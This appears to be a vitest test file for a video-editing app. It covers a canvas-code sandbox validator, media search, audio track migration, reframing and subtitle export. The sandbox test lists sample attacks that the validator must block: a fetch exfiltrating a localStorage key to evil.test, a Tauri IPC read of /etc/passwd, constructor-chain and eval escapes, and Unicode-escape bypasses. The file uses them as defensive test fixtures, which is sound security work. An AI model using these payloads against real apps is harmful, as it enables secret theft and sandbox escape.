import { describe, expect, it } from "vitest";
import { searchProjectMedia, summarizeMediaForPrompt } from "./agent";
import {
  assertSafeSandboxKey,
  instrumentCustomCanvasCode,
  SANDBOX_KEY_GUARD_PARAM,
  SANDBOX_SHADOWED_GLOBALS,
  validateCustomCanvasSandbox,
} from "./canvasSandbox";
import { auditCustomCanvasCode } from "./critic";
import { normalizeProjectDetachedAudioTracks } from "./diffUtils";
import { compileMotionTemplateToCode, MOTION_TEMPLATES } from "./motionTemplates";
import { exportTimelineToSrt, smartAutoReframeTimeline } from "./studioFeatures";
import type { MediaAsset, Project, Timeline } from "./types";

function makeEvalAsset(id: string, caption: string, extra?: Partial<MediaAsset["signals"]>): MediaAsset {
  return {
    id,
    filename: `${id}.mp4`,
    path: `/tmp/${id}.mp4`,
    proxy_path: `/tmp/p_${id}.mp4`,
    thumb_path: `/tmp/t_${id}.jpg`,
    kind: "video",
    width: 1920,
    height: 1080,
    duration_sec: 10,
    fps: 30,
    has_audio: true,
    keyframes: [],
    signals: {
      sharpness: 82,
      brightness: 0.55,
      contrast: 0.55,
      saturation: 0.5,
      quality_score: 84,
      orientation: "landscape",
      scene_group: 1,
      culled: false,
      cull_reason: null,
      dominant_hex: "#445566",
      beats: [],
      energy_curve: [],
      speech_segments: [],
      visual_caption: caption,
      tags: [],
      ...extra,
    },
  };
}

describe("CustomCanvas static security sandbox", () => {
  it("allows every built-in MOGRT template and standard Canvas2D / fx.* code", () => {
    for (const tpl of Object.values(MOTION_TEMPLATES)) {
      const code = compileMotionTemplateToCode(tpl.id, tpl.defaultProps);
      expect(validateCustomCanvasSandbox(code)).toEqual({ ok: true });
    }

    const customOk = `
      const top = 48;
      const title = "Open Window & Fetch Coffee";
      ctx.save();
      fx.kineticTitle([title, "Berlin 2026"], w * 0.5, top + 120, t, { accentColor: accent });
      ctx.restore();
    `;
    expect(validateCustomCanvasSandbox(customOk)).toEqual({ ok: true });
  });

  it("blocks DOM, network, Tauri IPC, eval, dynamic import, Unicode/regex bypasses, and computed constructor escapes", () => {
    const staticAttacks = [
      'fetch("https://evil.test/exfil?k=" + localStorage.getItem("key"))',
      'window.__TAURI_INTERNALS__.invoke("read_file", { path: "/etc/passwd" })',
      'const g = "".constructor.constructor("return this")();',
      'const g = (()=>{})["constructor"]("return window")();',
      'const s = `${eval("1+1")}`;',
      'import("https://evil.test/mod.js")',
      'document.cookie = "x=1";',
      'while(true) { ctx.fillRect(0, 0, 1, 1); }',
      'setTimeout(() => {}, 10);',
      'const w = ctx.canvas.ownerDocument.defaultView;',
      'const u = wind\\u006fw;',
      '\\u0065val("1+1");',
      "const r = /'/; window.alert(1); // '",
      'const { ["con"+"structor"]: F } = ()=>{};',
      'top.location = "https://evil.test";',
      'open("https://evil.test");',
      'navigation.navigate("https://evil.test");',
      'new FontFace("x", "url(https://evil.test/a)").load();',
      'new RTCPeerConnection({ iceServers: [] });',
      'opener.postMessage("x", "*");',
    ];
    for (const payload of staticAttacks) {
      const res = validateCustomCanvasSandbox(payload);
      expect(res.ok, `Expected payload to be blocked statically: ${payload}`).toBe(false);
      expect(res.reason).toBeTruthy();
    }

    // Dynamic computed string-concatenation bypass MUST be blocked at runtime via __ovk instrumentation!
    const dynAttack = `
      const F = (()=>{})["con" + "structor"];
      return F("return 42")();
    `;
    const inst = instrumentCustomCanvasCode(dynAttack);
    expect(inst.ok).toBe(true);
    if (inst.ok) {
      const fn = new Function(
        "ctx",
        "w",
        "h",
        "t",
        "dur",
        "p",
        "accent",
        "fx",
        SANDBOX_KEY_GUARD_PARAM,
        ...SANDBOX_SHADOWED_GLOBALS,
        `"use strict";\n${inst.code}`
      );
      expect(() => fn({}, 1920, 1080, 1, 3, 0.3, "#fff", {}, assertSafeSandboxKey)).toThrow(
        /Blocked unsafe dynamic property access 'constructor'/
      );
    }

    // TOCTOU stateful toString() object can never swap from safe to "constructor"
    let calls = 0;
    const toctouKey = {
      toString() {
        return calls++ === 0 ? "constructor" : "safe";
      },
    };
    expect(() => assertSafeSandboxKey(toctouKey)).toThrow(/constructor/);
  });

  it("validates `const progress = ...` overlays cleanly in auditCustomCanvasCode without false positives", () => {
    const tl: Timeline = {
      id: "tl_audit",
      name: "main",
      width: 1920,
      height: 1080,
      fps: 30,
      video_clips: [],
      audio_clips: [],
      markers: [],
      overlays: [
        {
          id: "ov1",
          kind: "custom_canvas",
          timeline_start: 0,
          duration: 3,
          text: "Progress Bar",
          x: 0.5,
          y: 0.5,
          font_size: 40,
          color: "#fff",
          bg_color: "transparent",
          animation: "fade",
          render_code: `
            const progress = fx.easeOut(p);
            ctx.fillStyle = accent;
            ctx.fillRect(100, 100, 400 * progress, 24);
          `,
        },
      ],
    };
    const issues = auditCustomCanvasCode(tl);
    expect(issues.filter((i) => i.severity === "critical")).toHaveLength(0);
  });

  it("supports single-char and unspaced CJK queries in searchProjectMedia", () => {
    const cjkBin: MediaAsset[] = [
      makeEvalAsset("v01", "富士山雪景航拍", { hook_score: 9 }),
      makeEvalAsset("v02", "夕阳下的海边冲浪慢动作", { hook_score: 8 }),
      makeEvalAsset("v03", "城市地铁站人流", { hook_score: 4 }),
    ];
    const snow = searchProjectMedia(cjkBin, { query: "雪" });
    expect(snow.total_matches).toBe(1);
    expect(snow.matches[0]!.id).toBe("v01");

    const surf = searchProjectMedia(cjkBin, { query: "夕阳海边冲浪" });
    expect(surf.total_matches).toBe(1);
    expect(surf.matches[0]!.id).toBe("v02");
  });

  it("migrates legacy detached video audio on track 1 to A3+ via normalizeProjectDetachedAudioTracks", () => {
    const vidAsset = makeEvalAsset("v01", "Interview clip");
    const proj: Project = {
      version: 1,
      name: "Legacy",
      root_dir: "/tmp",
      project_dir: "/tmp/p1.vproj",
      assets: [vidAsset],
      active_branch: "main",
      branches: {
        main: {
          id: "tl1",
          name: "main",
          width: 1920,
          height: 1080,
          fps: 30,
          video_clips: [],
          audio_clips: [
            {
              id: "au-det-c01",
              asset_id: "v01",
              track: 1,
              timeline_start: 2,
              source_in: 0,
              duration: 5,
              volume: 1,
              fade_in: 0,
              fade_out: 0,
              duck_under_speech: false,
            },
          ],
          overlays: [],
          markers: [],
        },
      },
      duel_cards: [],
    };
    const migrated = normalizeProjectDetachedAudioTracks(proj);
    expect(migrated.branches.main!.audio_clips[0]!.track).toBe(3);
  });

  it("scales large Media Bins (>24 assets) cleanly and retrieves exact clips via searchProjectMedia", () => {
    const bigBin: MediaAsset[] = Array.from({ length: 40 }, (_, i) =>
      makeEvalAsset(
        `v${String(i + 1).padStart(2, "0")}`,
        i === 35
          ? "Close-up espresso latte art pour at Berlin cafe"
          : `City street clip ${i + 1}`,
        {
          usability: i === 35 ? "hero" : i === 2 ? "reject" : "usable",
          editorial_role: i === 35 ? "detail" : "cutaway",
          camera_stability: i === 35 ? 92 : 60,
          quality_score: i === 35 ? 95 : 70,
        }
      )
    );

    const summary = JSON.parse(summarizeMediaForPrompt(bigBin)) as {
      total_visual_assets?: number;
      omitted_visual_count?: number;
      large_bin_hint?: string;
      visual_assets: unknown[];
    };
    expect(summary.total_visual_assets).toBe(40);
    expect(summary.visual_assets.length).toBe(24);
    expect(summary.omitted_visual_count).toBe(16);
    expect(summary.large_bin_hint).toContain("search_project_media");

    const found = searchProjectMedia(bigBin, {
      query: "espresso cafe",
      editorial_role: "detail",
      min_stability: 80,
    });
    expect(found.total_matches).toBe(1);
    expect(found.matches[0]!.id).toBe("v36");
  });

  it("generates smooth multi-keyframe subject tracking in smartAutoReframeTimeline", () => {
    const assets = [makeEvalAsset("v01", "Runner crossing frame left to right")];
    const tl: Timeline = {
      id: "tl_reframe",
      name: "main",
      width: 1920,
      height: 1080,
      fps: 30,
      video_clips: [
        {
          id: "c01",
          asset_id: "v01",
          track: 1,
          timeline_start: 0,
          duration: 6,
          source_in: 1,
          motion: {
            start_scale: 1,
            end_scale: 1.05,
            start_x: 0.5,
            start_y: 0.5,
            end_x: 0.5,
            end_y: 0.5,
            easing: "linear",
          },
          transition_in: "cut",
          transition_sec: 0,
          color: { brightness: 0, contrast: 1, saturation: 1 },
          speed: 1,
          volume: 1,
          label: "Runner",
          alternatives: [],
        },
      ],
      audio_clips: [],
      overlays: [],
      markers: [],
    };
    const reframed = smartAutoReframeTimeline(tl, assets, 1080, 1920, undefined, {
      v01: [
        { t: 1.0, x: 0.25, y: 0.42 },
        { t: 4.0, x: 0.52, y: 0.44 },
        { t: 7.0, x: 0.78, y: 0.41 },
      ],
    });
    expect(reframed.width).toBe(1080);
    expect(reframed.height).toBe(1920);
    const clip = reframed.video_clips[0]!;
    expect(clip.keyframes?.x?.length).toBe(3);
    expect(clip.keyframes?.x?.[0]!.value).toBe(0.25);
    expect(clip.keyframes?.x?.[2]!.value).toBe(0.78);
  });

  it("exports timed subtitle overlays cleanly to SubRip (.srt) format", () => {
    const tl: Timeline = {
      id: "tl_srt",
      name: "main",
      width: 1920,
      height: 1080,
      fps: 30,
      video_clips: [],
      audio_clips: [],
      markers: [],
      overlays: [
        {
          id: "sub1",
          kind: "subtitle",
          timeline_start: 0.5,
          duration: 3.25,
          text: "Hello from Berlin!",
          subtext: "你好柏林",
          x: 0.5,
          y: 0.86,
          font_size: 36,
          color: "#fff",
          bg_color: "rgba(0,0,0,0.6)",
          animation: "fade",
        },
        {
          id: "sub2",
          kind: "subtitle",
          timeline_start: 4.0,
          duration: 2.5,
          text: "Let's explore the city.",
          subtext: "caption:pop",
          x: 0.5,
          y: 0.86,
          font_size: 36,
          color: "#fff",
          bg_color: "rgba(0,0,0,0.6)",
          animation: "fade",
        },
      ],
    };
    const srt = exportTimelineToSrt(tl);
    expect(srt).toContain("1\n00:00:00,500 --> 00:00:03,750\nHello from Berlin!\n你好柏林");
    expect(srt).toContain("2\n00:00:04,000 --> 00:00:06,500\nLet's explore the city.");
    expect(srt).not.toContain("caption:pop");
  });
});
